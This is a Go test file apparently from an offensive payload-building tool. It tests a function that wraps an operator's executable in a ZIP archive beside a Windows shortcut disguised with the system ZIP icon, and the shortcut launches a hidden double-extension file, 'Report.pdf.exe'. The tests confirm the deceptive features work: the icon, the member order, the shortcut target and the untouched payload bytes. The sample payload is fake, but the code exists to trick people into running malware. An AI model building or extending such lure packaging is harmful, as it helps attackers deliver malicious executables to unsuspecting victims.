package payload

// Tests for the ZIP wrapper (format=zip): a readable archive holding a
// ZIP-icon shortcut plus the operator's hidden exe.

import (
	"archive/zip"
	"bytes"
	"encoding/binary"
	"testing"
)

func TestBuildZIPWithLNK(t *testing.T) {
	payloadBytes := []byte("MZ-fake-exe-bytes")
	out, err := BuildZIPWithLNK("Report.zip.lnk", "Report.pdf.exe", payloadBytes)
	if err != nil {
		t.Fatalf("BuildZIPWithLNK: %v", err)
	}
	zr, err := zip.NewReader(bytes.NewReader(out), int64(len(out)))
	if err != nil {
		t.Fatalf("wrapper is not a readable zip: %v", err)
	}
	if len(zr.File) != 2 {
		t.Fatalf("zip members = %d, want 2", len(zr.File))
	}
	// The visible shortcut leads the listing; the hidden exe follows.
	if zr.File[0].Name != "Report.zip.lnk" || zr.File[1].Name != "Report.pdf.exe" {
		t.Fatalf("zip member order = %q, %q", zr.File[0].Name, zr.File[1].Name)
	}
	got := make(map[string][]byte, len(zr.File))
	for _, f := range zr.File {
		rc, oerr := f.Open()
		if oerr != nil {
			t.Fatalf("open %s: %v", f.Name, oerr)
		}
		var buf bytes.Buffer
		if _, cerr := buf.ReadFrom(rc); cerr != nil {
			t.Fatalf("read %s: %v", f.Name, cerr)
		}
		_ = rc.Close()
		got[f.Name] = buf.Bytes()
	}
	if !bytes.Equal(got["Report.pdf.exe"], payloadBytes) {
		t.Fatalf("payload bytes were modified: %q", got["Report.pdf.exe"])
	}
	lnk := got["Report.zip.lnk"]
	if len(lnk) < 0x4C || lnk[0] != 0x4C {
		t.Fatalf("shortcut header wrong: len=%d", len(lnk))
	}
	if binary.LittleEndian.Uint32(lnk[20:24])&0x40 == 0 {
		t.Fatal("shortcut lost HasIconLocation")
	}
	// The shortcut launches the hidden exe and carries the system ZIP icon (UTF-16LE).
	if !bytes.Contains(lnk, []byte("z\x00i\x00p\x00f\x00l\x00d\x00r\x00.\x00d\x00l\x00l")) {
		t.Fatal("shortcut icon is not the ZIP icon")
	}
	if !bytes.Contains(lnk, []byte("R\x00e\x00p\x00o\x00r\x00t\x00.\x00p\x00d\x00f\x00.\x00e\x00x\x00e")) {
		t.Fatal("shortcut does not target the hidden exe")
	}
	// Defaults: Report.zip.lnk + Report.pdf.exe.
	def, err := BuildZIPWithLNK("", "", []byte("MZ"))
	if err != nil {
		t.Fatalf("defaults refused: %v", err)
	}
	dz, err := zip.NewReader(bytes.NewReader(def), int64(len(def)))
	if err != nil || len(dz.File) != 2 {
		t.Fatalf("default wrapper unreadable: files=%d err=%v", len(dz.File), err)
	}
	if dz.File[0].Name != "Report.zip.lnk" || dz.File[1].Name != "Report.pdf.exe" {
		t.Fatalf("default member names = %q, %q", dz.File[0].Name, dz.File[1].Name)
	}
}

func TestBuildZIPWithLNKRejections(t *testing.T) {
	bad := []struct {
		name, lnk, exe string
		payload        []byte
	}{
		{"bad exe name", "Report.zip.lnk", "sub/Report.exe", []byte("MZ")},
		{"bad lnk name", `bad\Report.zip.lnk`, "Report.exe", []byte("MZ")},
		{"control char", "Report.zip.lnk", "Report.exe\n", []byte("MZ")},
		{"reserved char", "Report.zip.lnk", "Report?.exe", []byte("MZ")},
		{"dot name", "Report.zip.lnk", ".", []byte("MZ")},
		{"too long", "Report.zip.lnk", "a" + string(bytes.Repeat([]byte("b"), 128)), []byte("MZ")},
		{"same names", "same.exe", "same.exe", []byte("MZ")},
		{"case-equal names", "Report.EXE", "report.exe", []byte("MZ")},
		{"empty payload", "Report.zip.lnk", "Report.pdf.exe", nil},
		{"oversize payload", "Report.zip.lnk", "Report.pdf.exe", bytes.Repeat([]byte("M"), zipWrapperMaxPayload+1)},
	}
	for _, tc := range bad {
		if _, err := BuildZIPWithLNK(tc.lnk, tc.exe, tc.payload); err == nil {
			t.Errorf("%s: BuildZIPWithLNK accepted invalid input", tc.name)
		}
	}
	// Names at the length limit still build.
	long := string(bytes.Repeat([]byte("a"), 126)) + ".x"
	if _, err := BuildZIPWithLNK("Report.zip.lnk", long, []byte("MZ")); err != nil {
		t.Errorf("128-char exe name refused: %v", err)
	}
}
